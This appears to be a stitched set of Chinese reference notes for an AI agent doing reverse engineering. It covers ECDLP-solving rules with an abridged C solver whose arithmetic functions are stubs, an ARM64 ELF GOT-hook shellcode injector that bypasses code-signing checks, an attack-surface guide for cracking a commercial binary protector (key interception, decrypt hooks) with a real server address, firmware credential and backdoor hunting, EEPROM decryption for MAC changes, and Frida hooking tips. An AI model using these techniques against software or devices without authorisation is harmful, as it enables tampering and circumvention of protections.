    return (uint64_t)((unsigned __int128)a * b % p_val);
}
#endif

static inline uint64_t mod_add(uint64_t a, uint64_t b) { /* ... */ return a; }
static inline uint64_t mod_sub(uint64_t a, uint64_t b) { /* ... */ return a; }
static uint64_t mod_inv_fermat(uint64_t a) { /* ... */ return a; }

/* ===== DP 表 ===== */
typedef struct { uint64_t px, py, a, b; } DPEntry;
static DPEntry dp_table[MAX_DP];
static int dp_count = 0;
static volatile int g_found = 0;

#ifdef _WIN32
static CRITICAL_SECTION dp_lock;
#else
static pthread_mutex_t dp_lock = PTHREAD_MUTEX_INITIALIZER;
#endif

/* 随机游走、工作线程、main 等完整实现... */
```

> 完整 C 代码模板因篇幅限制在此精简。需要完整文件时，从原始 `ecdlp-solving.md` 的 §5 获取。

**编译命令**:

```bash
# Windows (MSVC)
cmd /c "call "<vcvarsall_path>" x86 && cl /O2 /Fe:solver.exe solver.c"

# Linux
gcc -O2 -pthread -o solver solver.c

# macOS
clang -O2 -o solver solver.c
```

<!-- from ecdlp-solving.md -->
# ECDLP 求解指南

> AI 编排器在遇到椭圆曲线离散对数问题 (ECDLP) 时按需加载。

| 当...时 | 使用本节 |
|---------|---------|
| 遇到椭圆曲线运算，需要选择算法 | §1 算法选择 |
| 确认必须用 C/C++ 实现 | §2 强制规则 |
| 需要对比不同曲线的性能预期 | §3 性能基准 |
| 实现 Pollard's rho 算法 | 详见 `ecdlp-pollard-rho.md` |
| 遇到非标准 ECDSA 或渐进策略问题 | 详见 `ecdlp-special-cases.md` |
| 求解过程中遇到异常行为 | §6 常见陷阱 |

## 1. 算法选择

| 曲线位数 | 算法 | 预估耗时 | 内存 |
|---------|------|---------|------|
| ≤ 32 bit | 暴力枚举 | < 1s (C) | 极低 |
| 33-64 bit | **并行 Pollard's rho + DP** | 分钟级 (C, 8线程) | 极低+DP表 |
| 33-64 bit | Pollard's rho（单线程） | 分钟-小时级 (C) | 极低 |
| 33-64 bit | Baby-step Giant-step | 分钟级 (C) | O(√n) |
| > 64 bit | 并行 Pollard's rho + DP | 天-年级 | 极低+DP表 |
| > 128 bit | **不可行** | 理论上不可能 | — |

**首选**: 并行 Pollard's rho + DP（低内存、多线程加速、DP 碰撞检测）

## 2. 强制规则

> **64-bit 以上曲线的 ECDLP → 必须用 C/C++ 实现**

- When 曲线位数 > 64, Agent 必须用 C/C++ 实现（Python 太慢）
- When 曲线位数 ≤ 64, Agent 可以用 Python 原型验证正确性后再转 C
- When 编译 C 代码, Agent 必须使用 `/O2`(MSVC) 或 `-O2`(gcc/clang)

## 3. 性能基准

| 曲线位数 | 单线程 C | 8线程+DP | Python 原型 |
|---------|---------|---------|------------|
| 32 bit | < 1s | < 1s | ~10s |
| 64 bit | ~33min | ~40s | >24h |
| 128 bit | >1年 | ~1周 | 不可能 |

## 4. 并行 Pollard's rho + DP 概述

> 完整实现模板见 `ecdlp-pollard-rho.md`。

**核心思想**：多个线程各自从独立随机起点出发，沿椭圆曲线随机游走。每个线程只记录"特殊点"（Distinguished Points）到共享 DP 表。当两个不同线程记录了相同的 DP 时（碰撞），即可求解离散对数。

**线程数选择**：`线程数 = min(CPU 核心数, 曲线位数 / 8, 16)`

**结果计算**：
1. 线程 A 记录: DP = a₁·G + b₁·target
2. 线程 B 记录: DP = a₂·G + b₂·target
3. 如果 DP 相同: (a₁-a₂)·G = (b₂-b₁)·target
4. k = (a₁-a₂) · (b₂-b₁)⁻¹ mod n

## 5. 特殊约束与渐进策略

> 完整内容见 `ecdlp-special-cases.md`。

- When 遇到非标准 ECDSA（如 r=1 约束）, Agent 必须调整目标函数
- When n > p, Agent 必须严格区分 mod n 和 mod p
- When 性能不足, Agent 必须按渐进策略逐步升级：Python 原型 → C 单线程 → C 并行

## 6. 常见陷阱

| 陷阱 | 说明 |
|------|------|
| 忘记 mod n vs mod p | 曲线坐标 mod p，标量运算 mod n，混淆会导致完全错误的结果 |
| 点在曲线上检查 | 每次点运算后检查结果是否在曲线上，帮助发现计算错误 |
| 无穷远点处理 | 点加时两个相同点需要用 point_double 而非 point_add |
| 字节序 | 二进制中的大整数可能是大端序，需要转换 |
| 素性检查 | 曲线参数 n 必须是素数，否则 Pollard's rho 不适用 |
| DP mask 选择 | d 太小 → DP 表爆炸（内存不足）；d 太大 → 碰撞太慢。推荐 d = 曲线位数/2 - 4 |
| MSVC 无 `__int128` | MSVC 用 `__umul128`（`#include <intrin.h>`）实现 64x64→128 |

<!-- from ecdlp-special-cases.md -->
# ECDLP 特殊约束与渐进策略

> 非标准 ECDSA 实现、渐进求解策略、常见陷阱。
> 前置知识：`ecdlp-solving.md`。

---

## 特殊约束：非标准 ECDSA

某些实现（如 CryptoPP）可能要求 r=1，而非标准 ECDSA 的 r∈[1,n-1]。

### r=1 约束

- **特征**: 验证函数中有类似 `Compare(r, Integer(1)) == 0` 的检查
- **含义**: 不是求解任意 k，而是要求 `(k·G).x mod n == 1`
- **求解方法**: ECDLP 目标从"任意 r"变为"r=1"，即找 k 使得 k·G 的 x 坐标 mod n 等于 1
- **验证**: 确认点 (1, y) 在曲线上且在子群中

### n > p 异常

某些库（如 CryptoPP）可能接受 n > p 的曲线参数，虽然这违反 Hasse's bound（`|n - p - 1| ≤ 2√p`）。

- **影响**: 标量运算 mod n 和坐标运算 mod p 的值域不同，计算时必须严格区分
- **对策**: 不要假设 n ≈ p，始终在标量运算中用 n、坐标运算中用 p

---

## 渐进策略

1. **Python 原型**（~30 分钟）
   - 用 gmpy2 实现曲线运算
   - 用小曲线（已知答案）验证正确性
   - 用目标曲线测试几步，确认算法无误

2. **性能估算**（~5 分钟）
   - Python 跑 1000 步计时
   - 估算总步数 = √n
   - If Python 需要超过 30 分钟 → 转 C

3. **C 实现**（~60 分钟）
   - 复制 Python 的曲线参数
   - 用 128-bit 整数或 GMP 实现模运算
   - 编译优化：`/O2` (MSVC) 或 `-O2` (gcc/clang)
   - 通过 subprocess 从 Python 调用

4. **并行化决策**（在 C 单线程验证后）
   - 单线程 C 跑 1000 步计时
   - If 预估总耗时 > 5 分钟 → 改用并行 DP 版本
   - 线程数 = min(CPU 核心数, 曲线位数/8)
   - 预期加速: ~50x（8 线程 vs 单线程）

5. **验证**（~10 分钟）
   - C 输出与 Python 原型（小规模）一致
   - 用 Unicorn 模拟原二进制的验证函数确认结果

<!-- from elf-got-patcher.md -->
# elf-got-patcher：ARM64 ELF GOT Hook 注入工具

> 仓库：https://github.com/LeoChen-CoreMind/elf-got-patcher
> 用途：纯 C shellcode + JSON 配置驱动的 GOT hook，零侵入修改 ELF
> 架构：ARM64 (AArch64)，PIE 目标

## 触发条件

当用户需要以下操作时加载本文件：
- hook/劫持 ELF 的外部函数调用（GOT hook）
- 注入 shellcode 到 ARM64 二进制
- 替换出站网络数据（如修改 App ID、协议字段）
- 分析 OLLVM 混淆二进制的网络行为
- 在 .init_array 执行初始化时注入自定义逻辑
- 需要绕过代码签名校验（不改代码段，只改 GOT）

## 工具定位

| 场景 | 推荐方案 |
|------|---------|
| 只需跳过一个条件分支 | radare2 手动 patch（更简单） |
| 需要 hook 外部函数/拦截数据流 | elf-got-patcher |
| 目标有 OLLVM GOT 混淆 | elf-got-patcher（内置 got_addend 解混淆） |
| 需要运行时动态 hook | Frida（更灵活但需 root） |

## 快速使用

### 编译

```bash
# 需要 Android NDK（设置 ANDROID_NDK 环境变量）
# Windows: build.bat
# Linux/Mac:
cd shellcode && make NDK=$ANDROID_NDK
cd ../patcher && gcc -O2 -o patcher main.c
```

### Patch 流程

```bash
# 1. 编译 shellcode
build.bat          # 或 make

# 2. 准备 JSON 配置（参考 configs/ 下的模板）

# 3. 运行 patcher
./patcher.exe configs/my_target.json

# 4. 推送到设备
adb push output_patched /data/local/tmp/
adb shell "su -c 'cp /data/local/tmp/output_patched /target/path; chmod 755 /target/path'"
```

## JSON 配置字段速查

| 字段 | 含义 | 获取方式 |
|------|------|----------|
| `input` | 原始 ELF 路径 | — |
| `output` | 输出路径 | — |
| `payload` | shellcode/hook.bin 路径 | — |
| `cave_va` / `cave_off` | code cave 地址 | `readelf -l` 找 r-x PT_LOAD 零填充区 |
| `rela_addend_off` | RELA addend 偏移 | `readelf -r` 找 `.init_array` 的 `R_AARCH64_RELATIVE` |
| `orig_init` | 原始 init VA | RELA addend 原值 |
| `got_sendto` | 目标函数 GOT VA | IDA 跟踪 wrapper → LDR 取 GOT |
| `got_addend` | GOT 混淆常量 | IDA 中 wrapper 的 MOVZ+MOVK×3（0=无混淆） |
| `saved_sendto` | BSS 空闲槽 VA | `readelf -l` 末尾 rw- PT_LOAD 的 BSS 区 |
| `needle` / `replace` | 搜索/替换字符串 | 应用特定（必须等长，≤32字节） |
| `scan_max` | 最大扫描字节数 | 防越界，建议 504 |
| `debug_flag` | 调试开关 | 0=关，1=开 |
| `debug_path` | 日志路径 | 设备上的路径 |

## 工作原理

```
程序启动
  │
  ├─ 动态链接器解析 .init_array
  │   └─ RELA addend 指向 cave → 调用 init_wrapper()
  │       ├─ ① 调用原始 init（保持程序语义）
  │       ├─ ② 读 GOT[target]，减去混淆常量 → 真实函数地址
  │       ├─ ③ 真实地址存入 BSS 槽
  │       └─ ④ hook_func 写入 GOT[target]
  │
  └─ 程序调用 target_func()
      └─ 实际跳转 hook_func()
          ├─ 扫描 buf，替换 needle → replace
          └─ 尾调用真实 target_func()
```

## Hook 其他函数

默认 hook `sendto`。Hook 其他函数：

1. 修改 `hook.c` 中 `[CUSTOMIZE]` 注释处的 typedef 和函数签名
2. 调整 `scan_and_replace` 的 buffer/length 参数
3. JSON 中 `got_sendto` 填目标函数的 GOT VA
4. 参数布局相同的函数（如 `write`、`send`）只改 JSON 地址即可

## 关键设计

| 特性 | 说明 |
|------|------|
| 纯 C shellcode | 不用手编 ARM64 hex，可读可改 |
| `-mcmodel=tiny` | 纯 PC 相对寻址，任意 code cave 都能工作 |
| 哨兵配置池 | `0xCAFEBABE` 标记，patcher 动态填充地址 |
| ASLR 安全 | 运行时计算基址偏移 |
| 零侵入 | 只写 code cave + 改 RELA addend，不动代码段 |

## 常见问题

| 问题 | 解决 |
|------|------|
| code cave 找不到 | `readelf -l` 找 r-x PT_LOAD 段末尾的零填充 |
| GOT 混淆解不开 | IDA 中找 MOVZ+MOVK×3 指令序列，提取 64 位常量 |
| hook 后 crash | 检查 `got_addend` 是否正确，BSS 槽是否真的空闲 |
| 函数参数布局不同 | 修改 hook.c 中的参数顺序和传递方式 |

<!-- from elvmp-analysis-workflow.md -->
# ELVMP 分析工作流

> SHVMP v3.0 保护的 .elvmp 文件分析方法论。基于 ADLI.full.noad.elvmp 实战（2026-07）。

## 识别 .elvmp 文件

`.elvmp` 是 SHVMP 保护器的输出格式。本质上是一个 ELF loader + 附加加密 payload。

```bash
file target.elvmp
# 期望: ELF 64-bit LSB pie executable, ARM aarch64, dynamically linked
```

## 快速分析流程

### Step 1: 结构识别

```bash
# ELF 头 + 节表大小
readelf -h target.elvmp          # 入口点、段数、节表偏移
readelf -S target.elvmp          # 节详情，找到最后节的 end offset
readelf -l target.elvmp          # LOAD 段，检查有无 RWX

# 文件大小 vs ELF 大小
wc -c target.elvmp               # 总大小
# 最后节 end offset = ELF 实际大小
# 差值 = 附加加密 payload 大小
```

**关键判断：** 文件大小 >> 节表总大小 → 有附加加密 payload。

### Step 2: 附加数据检测

```python
# Python 熵值检测
import math
with open('target.elvmp', 'rb') as f:
    data = f.read()

# 找到 ELF 节表结束位置（从 readelf -S 输出计算）
elf_end = 0x629a  # 示例
appended = data[elf_end:]

freq = [0]*256
for b in appended[:100000]:
    freq[b] += 1
total = min(len(appended), 100000)
entropy = -sum((f/total) * math.log2(f/total) for f in freq if f > 0)
print(f'Entropy: {entropy:.2f}')  # >7.9 = 强加密

# 搜索已知签名
import re
for m in re.finditer(b'\x1f\x8b', appended[:100000]):
    print(f'Gzip at {hex(elf_end + m.start())}')
for m in re.finditer(b'PK', appended[:100000]):
    print(f'ZIP at {hex(elf_end + m.start())}')
```

### Step 3: 符号表分析

```bash
# Loader 函数（.symtab，若未 strip）
readelf -s target.elvmp | grep -E "FUNC|OBJECT" | grep -v UND
```

**典型 loader 函数：**

| 函数名 | 用途 |
|--------|------|
| `main` | 主入口，orchestration |
| `derive_key` | 本地密钥派生 |
| `decrypt_data` | 核心解密 |
| `decrypt_sensitive_sections` | 敏感节解密 |
| `fetch_key2_from_server` | 网络密钥获取 |
| `aes_ctr_crypt` | AES-CTR 实现 |
| `chacha20_crypt` | ChaCha20 实现 |
| `crc32_calc` | 完整性校验 |

### Step 4: 字符串提取

```bash
# 关键字符串
strings -n 8 target.elvmp | grep -iE "http|server|api|key|nonce|decrypt|aes|chacha|shvmp|loader|fingerprint"

# 混淆路径（/proc 变体）
strings -n 4 target.elvmp | grep "/proc"
```

**常见泄露：**
- 服务端 URL（如 `http://38.76.190.200:8080/api`）
- User-Agent（如 `shvmp-loader/3.0`）
- 请求格式（如 `{"elf_fingerprint":"%s"}`）
- 密钥字段名（如 `"key2"`, `"nonce"`）
- 混淆的 /proc 路径

### Step 5: 依赖库分析

```bash
readelf -d target.elvmp | grep NEEDED
```

**最小 loader 依赖：** 仅 libdl.so + libc.so
**完整应用依赖：** liblog, libandroid, libEGL, libGLESv3, libz 等

### Step 6: 被保护应用识别

从 .symtab 提取 payload 内的应用符号（若 loader 未 strip 且 payload 符号泄露）：

```bash
readelf -s target.elvmp | grep -v UND | grep -v "$" | awk '{print $8}' | sort -u
```

## 攻击面评估

| 方法 | 难度 | 前提 |
|------|------|------|
| HTTP 中间人截获密钥 | 低 | HTTP 明文传输，无需 TLS 绕过 |
| Hook `fetch_key2_from_server` | 低 | loader 未 strip，函数名可见 |
| Hook `decrypt_data` | 低 | dump 解密后 payload |
| Hook `execve` | 低 | 拦截最终执行的 ELF |
| 静态 derive_key 逆向 | 中 | 需反汇编分析密钥派生算法 |
| CRC32 绕过 | 低 | 修改 payload 后重算 CRC32 |

**最大弱点：** HTTP 明文传输密钥 + loader 符号完整。

## 与原始二进制对比

当同时有原始（未保护）和 .elvmp（保护后）版本时：

| 维度 | 原始 | .elvmp |
|------|------|--------|
| 大小 | N MB | ~2N MB (loader + 加密 payload) |
| Strip | 通常已 strip | loader 可能未 strip |
| .text | 全功能代码 | 仅 loader (~15-25KB) |
| 加密 | 无 | AES-CTR + ChaCha20 |
| 网络 | 可能无 | HTTP 到管理平台 |
| 反分析 | 可能有 | /proc 混淆 + ptrace + 进程隐藏 |

## 竞品报告格式

分析 .elvmp 时使用以下结构输出：

1. 基本信息（格式/大小/编译器/strip 状态）
2. 二进制结构（节表/LOAD 段/附加数据）
3. Loader 核心函数
4. 加密/密钥架构
5. 被保护应用内容
6. 反分析能力
7. 关键字符串清单
8. 与参考架构对比
9. 攻击面分析
10. 结论

## 实战案例

### ADLI.full.noad.elvmp

- 13MB ARM64 Android ELF, NDK r27d, loader 未 strip
- 25KB loader + 13.26MB 加密 payload (entropy 7.96)
- 双算法: AES-256-CTR + ChaCha20
- 两阶段密钥: derive_key (本地) + fetch_key2_from_server (HTTP)
- 服务端: http://38.76.190.200:8080/api (shvmp-loader/3.0)
- Payload 内含: C++ GUI 应用 (EGL/Vulkan/ImGui, TimeDriver, Touch, ImageDraw)
- /proc 混淆: `/proc/se/proc/sylf/e`, `/proc/cps/kerneluinf`

### qihuai追踪1.7 (原始版)

- 5.9MB ARM64 Android ELF, 已 strip, 无附加数据
- .text 2.2MB, .rodata 2.7MB — 全功能应用
- 依赖: libEGL, libGLESv3, libandroid, libz
- 功能: 双渲染引擎 (EGL+Vulkan), ImGui overlay, TwT_driver 内核驱动
- 瞄准系统: 多模式 + 陀螺仪 + 触摸瞄准 + 独立线程
- SurfaceComposerClient 系统级覆盖层
- 无任何保护: 无加密、无 HWID、无卡密、无服务端验证

<!-- from firmware-analysis-methodology.md -->
# 固件分析方法论

> IoT/嵌入式固件逆向、提取、分析系统化流程

## 一、固件获取

### 1.1 常见来源
```bash
# 官网下载
# OTA 更新包
# 设备 dump (SPI flash / JTAG / UART)
# 固件库 (firmware.re)
```

### 1.2 固件格式识别
```bash
# file 命令
file firmware.bin

# binwalk 识别
binwalk firmware.bin

# 查找 Magic
binwalk -A firmware.bin  # 所有签名
binwalk -R "UBI#" firmware.bin  # 特定签名
```

## 二、固件解包

### 2.1 binwalk 自动提取
```bash
# 递归提取
binwalk -e firmware.bin
binwalk -eM firmware.bin  # 递归 + 合并

# 指定输出目录
binwalk -e -C output_dir firmware.bin

# 强制提取 (忽略校验)
binwalk --dd=".*" firmware.bin
```

### 2.2 手动提取
```bash
# SquashFS
unsquashfs filesystem.squashfs

# JFFS2
jefferson firmware.jffs2

# UBIFS
ubireader_extract_images firmware.ubi
ubireader_extract_files firmware.ubi

# CramFS
fsck.cramfs --extract cramfs.img

# YAFFS
unyaffs yaffs.img output_dir/
```

### 2.3 加密固件处理
```bash
# 检测加密
binwalk -E firmware.bin  # 熵分析

# 高熵区域 (>7.5) = 可能加密/压缩
# 低熵区域 = 代码/数据

# 常见解密
# 1. XOR 密钥在 bootloader 中
# 2. AES 密钥在设备硬件中
# 3. 固件签名验证
```

## 三、文件系统分析

### 3.1 目录结构分析
```bash
# 查找关键文件
find . -name "*.conf" -o -name "*.cfg" -o -name "*.ini"
find . -name "*.key" -o -name "*.pem" -o -name "*.crt"
find . -name "*.sh" -o -name "*.lua" -o -name "*.py"
find . -name "passwd" -o -name "shadow" -o -name "hosts"

# 查找硬编码凭证
grep -r "password" . 2>/dev/null
grep -r "admin" . 2>/dev/null
grep -r "key" . 2>/dev/null
```

### 3.2 二进制分析
```bash
# 识别架构
file bin/busybox
readelf -h bin/busybox

# 查找后门
strings bin/httpd | grep -i "shell\|exec\|cmd\|command"
strings bin/httpd | grep -i "admin\|root\|password"

# 查找远程访问
strings bin/sshd | grep -i "permit\|auth\|login"
```

### 3.3 网络配置分析
```bash
# 查找网络配置
cat etc/resolv.conf
cat etc/hosts
cat etc/network/interfaces

# 查找服务配置
cat etc/init.d/*
cat etc/crontab

# 查找 web 服务
find . -name "*.html" -o -name "*.js" -o -name "*.php"
find . -name "lighttpd*" -o -name "nginx*" -o -name "httpd*"
```

## 四、漏洞挖掘

### 4.1 常见漏洞类型
| 类型 | 检测方法 |
|------|---------|
| 命令注入 | grep "system\|popen\|exec" |
| 缓冲区溢出 | grep "strcpy\|strcat\|sprintf" |
| 硬编码凭证 | strings + grep |
| 后门 | 反汇编 + 行为分析 |
| 弱加密 | 检查加密库版本 |

### 4.2 命令注入检测
```bash
# 查找 system() 调用
strings bin/httpd | grep "system"
grep -r "system(" source/
grep -r "popen(" source/
grep -r "exec(" source/
```

### 4.3 缓冲区溢出检测
```bash
# 查找不安全函数
strings bin/httpd | grep -E "strcpy|strcat|sprintf|gets|scanf"

# 查找栈保护
readelf -s bin/httpd | grep "stack_chk"
```

## 五、动态分析

### 5.1 QEMU 模拟
```bash
# 静态二进制
qemu-arm bin/busybox

# 动态二进制 (需要库)
qemu-arm -L /path/to/libs bin/httpd

# 用户模式模拟
qemu-arm -g 1234 -L /path/to/libs bin/httpd
# 另一个终端
gdb-multiarch -ex "target remote :1234"
```

### 5.2 Firmadyne/FirmAE
```bash
# 自动化固件模拟
# Firmadyne
./analyze.py firmware.bin

# FirmAE
./run.sh -r <brand> firmware.bin
```

## 六、工具链

| 工具 | 用途 |
|------|------|
| binwalk | 固件解包/分析 |
| unsquashfs | SquashFS 解包 |
| jefferson | JFFS2 解包 |
| ubireader | UBIFS 解包 |
| qemu-arm | ARM 模拟 |
| gdb-multiarch | 多架构调试 |
| Firmadyne | 自动化固件模拟 |
| FirmAE | 固件仿真分析 |
| firmware.re | 固件库 |
| FACT | 固件分析工具 |

<!-- from firmware-eeprom-analysis.md -->
# 固件/驱动 EEPROM 数据分析方法论

> 分析驱动包中的加密 EEPROM 数据、固件 blob、校准文件的通用思路。适用于 WiFi/BT/网卡等外设驱动。

## 典型场景

- 用户拿到驱动包，想修改 MAC 地址、校准参数、region 等硬件级配置
- 需要判断数据文件是否加密、用什么加密、能否解密修改

## 分析流程

### 1. 识别文件类型

```bash
file *.dat *.bin           # 基本类型检测
xxd file.dat | head -20    # 查看 header/magic
ls -la *.dat               # 文件大小分布
```

常见文件角色：
| 文件模式 | 典型用途 |
|---------|---------|
| `mtkwl*.dat` / `mtkbt*.dat` | MTK WiFi/BT EEPROM 校准数据（通常加密） |
| `*_RAM_CODE_*.bin` | 芯片运行固件（加载到 RAM 执行） |
| `*_patch_mcu_*.bin` | MCU 补丁固件 |
| `EEPROM_*.bin` | 明文 EEPROM 镜像（罕见，通常是厂商内部） |

### 2. 判断是否加密

**Shannon 熵分析**（最关键指标）：

```python
import math
from collections import Counter

def block_entropy(data):
    counts = Counter(data)
    length = len(data)
    return -sum((c/length) * math.log2(c/length) for c in counts.values())

# 分块检查
for offset in range(0, len(data), 0x1000):
    block = data[offset:offset+0x1000]
    print(f'0x{offset:05x}: entropy={block_entropy(block):.3f}')
```

| 熵值 | 含义 |
|------|------|
| < 5.0 | 可能是填充/压缩数据 |
| 5.0-7.5 | 有结构的数据（明文配置、固件代码） |
| 7.5-7.99 | 强压缩或轻度加密 |
| **≈ 8.0** | **强加密（AES 等）或高熵固件** |

**辅助判断**：
- `strings` 能提取出可读文本 → 未加密或仅压缩
- 所有 block 熵值均匀 ≈ 8.0 → AES-ECB/CBC 等强加密
- 头部低熵 + 后续高熵 → 可能是明文 header + 加密 body

### 3. 从驱动二进制提取加密信息

```bash
# 关键函数名搜索
strings driver.sys | grep -iE "Decrypt|AES|encrypt|key|cipher|BCrypt|CryptoAPI"
strings driver.sys | grep -iE "EEPROM|eeprom|ee_data|dat_file|LoadFirmware"
strings driver.sys | grep -iE "MAC|addr|PermanentAddress|NetworkAddress|LocalMAC"

# 源码路径泄露（关键！）
strings driver.sys | grep -iE "\\\\.*\\.c$|\\\\.*\\.cpp$"
# → 暴露内部模块名和加密实现文件

# 检查 Windows 驱动的 PE section
python3 -c "
import struct
data = open('driver.sys', 'rb').read()
pe_off = struct.unpack('<I', data[0x3c:0x40])[0]
nsec = struct.unpack('<H', data[pe_off+6:pe_off+8])[0]
opt_size = struct.unpack('<H', data[pe_off+20:pe_off+22])[0]
sec_start = pe_off + 24 + opt_size
for i in range(nsec):
    s = sec_start + i*40
    name = data[s:s+8].rstrip(b'\x00').decode()
    va = struct.unpack('<I', data[s+12:s+16])[0]
    ro = struct.unpack('<I', data[s+20:s+24])[0]
    rs = struct.unpack('<I', data[s+16:s+20])[0]
    print(f'{name}: VA=0x{va:x} RawOff=0x{ro:x} RawSize=0x{rs:x}')
"
```

### 4. MTK 驱动特殊模式

MTK WiFi/BT 驱动的 DAT 文件特征：
- **Magic**: `77 63 36 BE` (LE: 0xBE366377)
- **加密**: AES（Windows 驱动用 BCrypt API）
- **源码参考**: `skudecrypt.c`（SKU 数据解密模块）
- **密钥**: 硬编码在驱动 .rdata section 中，需逆向 `DecryptDATfile` 函数定位
- **MAC 地址位置**: EEPROM offset 0x04（标准 MTK 格式，6 字节）

MTK EEPROM 文件名映射（驱动 strings 中可见）：
```
EEPROM_MT7961_1.bin  → mtkwl1.dat / mtkwl1_2.dat
EEPROM_MT7922_1.bin  → mtkwl2.dat / mtkwl2_2.dat / mtkwl2s.dat
EEPROM_MT7902_1.bin  → 对应 mtkwl3/mt7902 的 DAT
EEPROM_MT7920_1.bin  → mtkwl4.dat
```

### 5. MAC 地址修改方案评估

| 方案 | 持久性 | 难度 | 适用场景 |
|------|--------|------|---------|
| OS 层覆盖（Windows 设备管理器 / Linux ip link） | 重启失效 | ★☆☆ | 临时测试 |
| 注册表 NetworkAddress | 驱动更新失效 | ★☆☆ | Windows 长期使用 |
| Linux mt76 debugfs 写 EEPROM | **永久** | ★★☆ | 有 Linux 环境 |
| 解密 DAT → 修改 → 重新加载 | 取决于实现 | ★★★ | 无 Linux / 需批量 |
| CH341A 编程器直接写 SPI Flash | **永久** | ★★★ | 外置 EEPROM 芯片 |

**Linux mt76 写 EEPROM（最推荐的硬件级方案）**：
```bash
# 读取当前 EEPROM
cat /sys/kernel/debug/ieee80211/phy0/mt76/eeprom | xxd | head
# MAC 通常在 offset 0x04-0x09
# 写入（需要 mt76 工具或自定义脚本）
```

### 6. 解密 DAT 文件的逆向要点

当必须解密 DAT 时：

1. **定位解密函数**: 搜索 `Decrypt`、`AES`、`BCrypt` 相关字符串
2. **追踪密钥来源**: 
   - Windows 驱动用 BCrypt API → 密钥通过 `BCryptGenerateSymmetricKey` 导入
   - 密钥通常在 .rdata section 中硬编码（16/32 字节）
   - 用 IDA/r2 追踪解密函数中的 LEA 指令找到密钥地址
3. **判断加密模式**: AES-ECB（每块独立）vs AES-CBC（有 IV）
4. **校验机制**: 修改后需通过驱动的完整性校验（签名/CRC）

## 常见陷阱

| 问题 | 原因 | 解决 |
|------|------|------|
| DAT 修改后驱动加载失败 | 驱动有签名校验或 CRC | 需要同时 patch 校验逻辑 |
| 熵值 ≈ 8.0 但不是加密 | 固件本身高熵（压缩/随机填充） | 检查 magic header 和 strings |
| 找不到 AES 密钥 | 密钥经过派生（PBKDF2 等） | 追踪完整密钥派生链 |
| MAC 修改后被还原 | 驱动从 EEPROM 重新读取 | 需要修改 EEPROM 本身 |
| Linux mt76 debugfs 无权限 | 需要 root + 内核 debugfs 启用 | `sudo mount -t debugfs none /sys/kernel/debug` |

<!-- from frida-17x-android-compatible.md -->
# Frida 17.x Android 兼容写法速查

## 核心 API 变更 (17.x)

| 旧 API (≤16.x) | 新 API (17.x) | 说明 |
|---|---|---|
| `Module.findExportByName('libc.so', 'open')` | `Process.findModuleByName('libc.so').enumerateExports()` 遍历 | findExportByName/getExportByName 在 17.x Android 上 TypeError |
| `Memory.readByteArray(addr, len)` | `addr.readByteArray(len)` | Memory.* 全局方法废弃 |
| `Memory.readUtf8String(addr, len)` | `addr.readUtf8String(len)` | 同上 |
| `--no-pause` 参数 | 不支持 | spawn 后手动 `device.resume(pid)` |

## 通用 findExport 兼容函数

```javascript
// 在脚本开头定义，所有 hook 统一调用此函数
function findExport(modName, expName) {
    var mod = Process.findModuleByName(modName);
    if (!mod) return null;
    var result = null;
    mod.enumerateExports().forEach(function(exp) {
        if (exp.name === expName && exp.type === 'function') {
            result = exp.address;
        }
    });
    return result;
}

// 用法
var mprotectAddr = findExport('libc.so', 'mprotect');
if (mprotectAddr) {
    Interceptor.attach(mprotectAddr, { /* ... */ });
}
```

## Spawn + Child Gating (处理 fork)

```python
import frida, time


# Spawn with environment
pid = device.spawn(
    ['/data/local/tmp/target'],
    env={'LD_LIBRARY_PATH': '/data/local/tmp:/system/lib64'},
    cwd='/data/local/tmp'
)

session = device.attach(pid)
script = session.create_script(open('hook.js').read())
script.on('message', lambda m, d: print(m.get('payload', m)))
script.load()

# Follow child processes (for forking binaries)
session.enable_child_gating()
device.on('child-added', lambda child: print(f'[CHILD] pid={child.pid}'))

device.resume(pid)
time.sleep(10)
session.detach()
```

## 内存 Dump (17.x 写法)

```javascript
var nbg = Process.findModuleByName('target');
if (nbg) {
    // RWX segment at vaddr 0x320000, size 0x12e7f0
    var rwxAddr = nbg.base.add(0x320000);
    
    // 17.x: address.readByteArray(length)
    var header = new Uint8Array(rwxAddr.readByteArray(256));
    var hex = '';
    for (var i = 0; i < header.length; i++) {
        hex += ('0' + header[i].toString(16)).slice(-2);
    }
    console.log('Header: ' + hex);
    
    // Entropy calculation
    var sample = new Uint8Array(rwxAddr.readByteArray(4096));
    var counts = new Array(256).fill(0);
    for (var j = 0; j < sample.length; j++) counts[sample[j]]++;
    var entropy = 0;
    for (var k = 0; k < 256; k++) {
        if (counts[k] > 0) {
            var p = counts[k] / sample.length;
            entropy -= p * Math.log2(p);
        }
    }
    console.log('Entropy: ' + entropy.toFixed(2));
}
```

## 常见坑

- `enumerateExports()` 返回数组，遍历匹配 `exp.name` 和 `exp.type === 'function'`
- 二进制完全 strip 后 `enumerateExports()` 返回空数组，但模块仍可 findModuleByName
- spawn 后必须 `device.resume(pid)` 才执行，hook 在 resume 前安装
- child gating 必须在 resume 前 enable
- 每个 hook 的 onEnter/onLeave 用 try/catch 包裹，一个 TypeError 会崩溃整个脚本
- `Memory.patchCode(addr, size, callback)` 在 17.x 中正常工作，用于运行时修改代码段（NOP 指令、修改跳转等）
- `Thread.sleep(seconds)` 可在 Interceptor.onEnter 中调用以阻塞线程（如阻止 exit 调用）
- shellcode 用 `svc #0` 直接系统调用时，libc exit/exit_group hook 不会触发 — 需要 patch shellcode 中的 svc 指令
- **360 jiagu 加固 app：`Java` is not defined**。jiagu hook 了 JNI 环境，Frida attach 后整个 `Java` 对象不存在（不是 `Java.perform` 失败，而是 `Java` 本身 undefined）。解决：不用 Java Bridge，用纯 Native API（`Process.enumerateModules()` + `addr.readByteArray()`）dump 解密后的 DEX。见 `skill-android/references/android-unpacking.md`
- **jiagu app `device.spawn()` 超时**：jiagu 解包过程导致 Frida 等待 app launch 超时。解决：用 `adb shell am start` 启动 app，等 6 秒后 `device.attach(pid)`
- **`Process.enumerateRanges` 脚本加载超时**：jiagu 映射大量内存区域（300+），全量枚举导致 `session.create_script()` 超时。解决：先用 `Process.enumerateModules()` 找 `base.odex`，按已知地址/大小定向 dump

<!-- from frida-17x-api.md -->
# Frida 17.x API 变化速查（通用）

> 从 frida 16.x 迁移到 17.x 时所有 API 变化的完整参考。适用于 PC 端（exe/dll/so/dylib）和移动端（APK/IPA）。

---

## 变化总览

| 领域 | 变化程度 | 说明 |
|------|---------|------|
| Module API | ⚠️ **重大变化** | `Module` 从静态对象变为构造函数 |
| Bridge API | ⚠️ **重大变化** | Java/ObjC/Swift Bridge 不再内置到 GumJS runtime |
